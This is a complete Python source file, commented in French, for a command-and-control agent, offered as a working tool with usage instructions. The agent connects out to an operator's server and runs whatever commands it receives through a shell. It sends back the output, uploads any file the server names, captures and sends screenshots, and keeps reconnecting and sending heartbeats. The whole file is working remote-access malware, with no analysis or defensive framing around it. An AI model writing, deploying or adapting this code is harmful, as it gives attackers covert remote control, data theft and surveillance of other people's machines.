#!/usr/bin/env python3
# agents/agent.py - Agent C2 avec auto-reconnexion

import socket
import subprocess
import base64
import hmac
import hashlib
import os
import sys
import time
import threading
import platform

class C2Agent:
    def __init__(self, server_ip, server_port, key, auto_reconnect=True):
        self.server_ip = server_ip
        self.server_port = server_port
        self.key = key.encode()
        self.socket = None
        self.running = True
        self.system = platform.system()
        self.auto_reconnect = auto_reconnect
        self.reconnect_delay = 10
        
    def connect(self):
        """Connexion au serveur C2 avec reconnexion automatique"""
        retry_count = 0
        
        while self.running:
            try:
                print(f"[+] Tentative de connexion à {self.server_ip}:{self.server_port}")
                
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.settimeout(30)
                self.socket.connect((self.server_ip, self.server_port))
                
                print(f"[+] Connecté au serveur {self.server_ip}:{self.server_port}")
                
                if self.authenticate():
                    print("[+] Authentification réussie")
                    retry_count = 0
                    
                    heartbeat_thread = threading.Thread(target=self.send_heartbeat)
                    heartbeat_thread.daemon = True
                    heartbeat_thread.start()
                    
                    self.command_loop()
                else:
                    print("[-] Échec authentification")
                    self.socket.close()
                    
            except socket.timeout:
                print(f"[-] Timeout connexion")
            except ConnectionRefusedError:
                print(f"[-] Connexion refusée - Serveur indisponible")
            except Exception as e:
                print(f"[-] Erreur connexion: {e}")
                
            if not self.auto_reconnect or not self.running:
                break
                
            retry_count += 1
            wait_time = min(self.reconnect_delay * retry_count, 60)
            print(f"[-] Reconnexion dans {wait_time} secondes... (tentative #{retry_count})")
            time.sleep(wait_time)
            
    def authenticate(self):
        try:
            data = self.socket.recv(1024).decode().strip()
            if not data.startswith("AUTH:"):
                return False
                
            challenge = data.split(":")[1]
            h = hmac.new(self.key, challenge.encode(), hashlib.sha256)
            response = h.hexdigest()
            self.socket.send(f"AUTH_RESPONSE:{response}\n".encode())
            return True
        except Exception as e:
            print(f"[-] Erreur authentification: {e}")
            return False
            
    def command_loop(self):
        while self.running:
            try:
                data = self.socket.recv(4096).decode().strip()
                if not data:
                    break
                    
                if data.startswith("CMD:"):
                    command = data[4:]
                    self.execute_command(command)
                elif data == "PING":
                    self.socket.send("PONG\n".encode())
            except Exception as e:
                print(f"[-] Erreur commande loop: {e}")
                break
                
    def execute_command(self, command):
        try:
            print(f"[+] Exécution: {command}")
            
            if command == "screenshot":
                self.take_screenshot()
                return
            elif command.startswith("download "):
                filepath = command[9:]
                self.download_file(filepath)
                return
            
            result = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, timeout=30)
            result_str = result.decode('utf-8', errors='ignore')
            
            max_size = 3000
            if len(result_str) > max_size:
                chunks = [result_str[i:i+max_size] for i in range(0, len(result_str), max_size)]
                for i, chunk in enumerate(chunks):
                    chunk_b64 = base64.b64encode(chunk.encode()).decode()
                    self.socket.send(f"RESULT_PART:{i}:{len(chunks)}:{chunk_b64}\n".encode())
            else:
                result_b64 = base64.b64encode(result_str.encode()).decode()
                self.socket.send(f"RESULT:{result_b64}\n".encode())
                
        except subprocess.TimeoutExpired:
            self.socket.send("ERROR:Command timeout\n".encode())
        except Exception as e:
            self.socket.send(f"ERROR:{str(e)}\n".encode())
            
    def download_file(self, filepath):
        try:
            if not os.path.exists(filepath):
                self.socket.send(f"ERROR:File not found\n".encode())
                return
            with open(filepath, 'rb') as f:
                data = f.read()
            data_b64 = base64.b64encode(data).decode()
            self.socket.send(f"FILE:{os.path.basename(filepath)}:{data_b64}\n".encode())
        except Exception as e:
            self.socket.send(f"ERROR:{str(e)}\n".encode())
            
    def take_screenshot(self):
        try:
            if self.system == "Linux":
                import pyscreenshot as ImageGrab
            else:
                import pyautogui as ImageGrab
                
            screenshot = ImageGrab.grab()
            temp_file = f"/tmp/screenshot_{int(time.time())}.png"
            screenshot.save(temp_file)
            
            with open(temp_file, 'rb') as f:
                data = f.read()
            os.remove(temp_file)
            
            data_b64 = base64.b64encode(data).decode()
            self.socket.send(f"FILE:screenshot.png:{data_b64}\n".encode())
        except Exception as e:
            self.socket.send(f"ERROR:Screenshot failed: {e}\n".encode())
            
    def send_heartbeat(self):
        while self.running:
            try:
                time.sleep(30)
                self.socket.send("PING\n".encode())
            except:
                break

if __name__ == "__main__":
    if len(sys.argv) < 4:
        print("Usage: python3 agent.py <SERVER_IP> <PORT> <KEY>")
        sys.exit(1)
        
    SERVER_IP = sys.argv[1]
    SERVER_PORT = int(sys.argv[2])
    SECRET_KEY = sys.argv[3]
    
    print(f"[+] Agent C2 v2.0")
    print(f"[+] Serveur: {SERVER_IP}:{SERVER_PORT}")
    print(f"[+] Auto-reconnect: True")
    
    agent = C2Agent(SERVER_IP, SERVER_PORT, SECRET_KEY)
    
    try:
        agent.connect()
    except KeyboardInterrupt:
        print("\n[!] Agent arrêté")
